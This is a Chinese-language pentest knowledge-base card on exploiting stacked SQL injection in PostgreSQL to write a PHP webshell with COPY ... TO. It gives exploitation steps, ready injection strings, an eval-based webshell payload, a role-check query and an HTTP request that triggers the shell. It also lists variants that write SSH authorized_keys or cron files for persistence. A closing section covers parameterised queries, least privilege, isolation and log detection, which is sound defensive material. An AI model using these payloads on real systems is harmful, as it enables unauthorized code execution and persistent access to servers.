---
id: web-generic-sqli-postgres-copy-to-file-webshell
title: PostgreSQL 堆叠注入 COPY ... TO 写文件 WebShell：以数据库进程用户把查询结果落盘到 Web 目录
type: scenario
domain: web
path: web/generic/sqli
technique: postgres-sqli-copy-to-file-webshell
tags:
- sqli
- postgresql
- stacked-queries
- copy-to
- file-write
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1201
  verified_at: '2026-12-14T00:55:12+08:00'
  notes: 已对照原文与2张图片核对：原文0x01 postgresql段给出同一行PoC（COPY (select ...) to /tmp/1.php），卡片补全了堆叠前提、pg_write_server_files角色、站库分离与umask边界，与原文一致；无比赛名与source字段，原文未声明受影响版本故未设置。
url: /docs/web/generic/sqli/web-generic-sqli-postgres-copy-to-file-webshell/
draft: false
kb_aliases:
- PostgreSQL COPY TO 写 webshell
- COPY (SELECT) TO 文件
- pg_write_server_files 写文件
- Postgres 注入写马
- COPY TO 落盘 webshell
---

## 一句话结论

PostgreSQL 应用的注入点支持堆叠查询、且数据库账号为超级用户或具备 `pg_write_server_files` 角色时，可用 `COPY (SELECT '<PHP 代码>') TO '<绝对路径>'` 把查询结果以数据库服务进程用户（通常 postgres）身份写到数据库服务器磁盘；若该路径落在与数据库同机的 Web 目录，访问落盘文件即得到 WebShell。

## 原理

- `COPY` 是 PostgreSQL 的顶层工具语句，`COPY (query) TO 'file'` 把查询结果按行写入服务器端文件。默认文本格式下每行一条记录、列以制表符分隔，因此单行单列的 `SELECT '<?php ...?>'` 落盘后就是「载荷 + 换行」；PHP 结束标签后的换行不影响解析。
- 写文件发生在数据库服务端：文件属主是运行 postgres 服务的 OS 用户，权限受服务端 umask 影响（常见 0644，Web 进程可读；若 umask 严格到 077，Web 进程读不到文件，马即失效）。目录必须对 postgres 用户可写，路径必须是绝对路径；对已存在的文件会截断覆盖。
- 权限模型：PostgreSQL 11 起，写服务器文件需要超级用户或 `pg_write_server_files` 角色（更早版本仅超级用户）。应用数据库账号被误配为 superuser 或授予该角色时手法成立。
- 为什么必须堆叠：COPY 不能出现在子查询或表达式中，只能在一次查询调用里以独立语句出现；因此要求驱动/接口允许以分号堆叠多条语句（如 `pg_query` 的简单查询协议，部分 PDO/ORM 的 exec 路径）。
- 与 `COPY ... TO PROGRAM` 的区别：TO PROGRAM 直接派生进程执行命令（要求 `pg_execute_server_program` 角色），本手法只落盘不执行命令，靠 Web 进程随后解析文件完成代码执行；与 `lo_export` 的区别是不依赖大对象接口，权限要求也不同。

## 触发条件

- 存在可堆叠的 SQL 注入（`;` 分隔的多条语句被执行）。
- 数据库账号为超级用户，或 PostgreSQL 11+ 拥有 `pg_write_server_files` 角色。
- 数据库与 Web 同机（站库分离时文件落在数据库主机，无法被 Web 解析；除非有共享卷/挂载的 Web 目录）。
- 目标目录对 postgres 进程用户可写、对 Web 进程用户可读，且该目录被 Web 服务器按脚本后缀解析。
- 注入结果可观测或可盲打（写文件本身可作为布尔信号：写入成功/失败）。

## 利用步骤

1. 确认注入可堆叠，并查当前账号权限：`'; SELECT current_user, rolsuper FROM pg_roles WHERE rolname=current_user--`；非超级用户再确认 `pg_has_role(current_user,'pg_write_server_files','member')`。
2. 确认数据库与 Web 是否同机，枚举或猜解 Web 根目录（报错信息、应用配置读取、`pg_ls_dir` 等）。
3. 用 COPY 写入最小 PHP 马：`'; COPY (SELECT '<?php @eval($_POST[c]);?>') TO '/var/www/html/x.php';--`。
4. 访问 `http://target/x.php`，POST `c=phpinfo();` 验证代码执行。
5. 若写入失败：检查角色、目录写权限与 umask（文件是否对 Web 用户可读）；可换共享目录/其他可写路径，或改用 `COPY ... TO PROGRAM`（需另一角色）。

## PoC

```sql
-- 原文最小示例：验证查询结果可落盘（/tmp 仅为演示路径，getshell 需写 Web 目录）
COPY (SELECT '<?php phpinfo();?>') TO '/tmp/1.php';

-- 注入点内堆叠，直接写 Web 目录
'; COPY (SELECT '<?php @eval($_POST[c]);?>') TO '/var/www/html/1.php';--

-- 权限确认
'; SELECT current_user, rolsuper FROM pg_roles WHERE rolname = current_user;--
```

```http
POST /1.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

c=phpinfo();
```

## 变体与关联

- 变体：覆盖任意 postgres 可写文件而不依赖 Web 目录——写 `~/.ssh/authorized_keys`（目录存在且权限合适时）、写 `/var/spool/cron/postgres`（cron 行以换行结尾，正好匹配 COPY 的行格式）、覆盖应用配置或计划任务脚本，把落盘升级为命令执行/持久化。
- 变体：用 `WITH (FORMAT csv)` 等格式选项控制行列分隔与引号；载荷含反斜杠时注意文本格式会对 `\` 做转义，可调整载荷或改用 CSV 避免破坏代码。
- 关联：[[web-generic-sqli-postgres-copy-to-program-rce]]（同库另一 sink：直接命令执行，要求 `pg_execute_server_program`）、[[web-generic-sqli-postgresql-lo-import-file-read-write]]（大对象读写文件，适合仅允许 SELECT 的场景）、[[web-generic-sqli-mysql-outfile-general-log-webshell]]（MySQL 同类落盘写马思路）、[[web-generic-sqli-mssql-stacked-xp-cmdshell]]、[[web-generic-sqli-sqlite-attach-database-php-webshell-proxy-ssrf]]（其他数据库写马对照）。
- 边界：站库分离、账号无写文件角色、驱动禁用多语句、目录不可写、Web 进程读不到落盘文件时均不成立。

## 检测与防御

- **根因修复**：全部 SQL 参数化，禁止字符串拼接；排序/表名等标识符走白名单映射。
- **最小权限**：应用数据库账号设为 `NOSUPERUSER`，不授予 `pg_write_server_files`/`pg_execute_server_program`；不同应用独立账号。
- **隔离**：站库分离部署；Web 目录对 postgres 用户不可写；收紧 umask，使数据库进程写出的文件默认不可被 Web 用户读取（纵深防御）。
- **检测**：PostgreSQL 日志/审计出现 `COPY (` 与 `TO '` 组合语句；Web 目录出现属主为 postgres 的新脚本文件；Web 访问日志对新增脚本的可疑 POST；WAF 对注入参数中的 `COPY`、`pg_` 等关键字告警。
- **响应**：删除异常落盘文件，排查同路径是否覆盖了正常文件（COPY 会截断覆盖），并审计同账号历史操作。
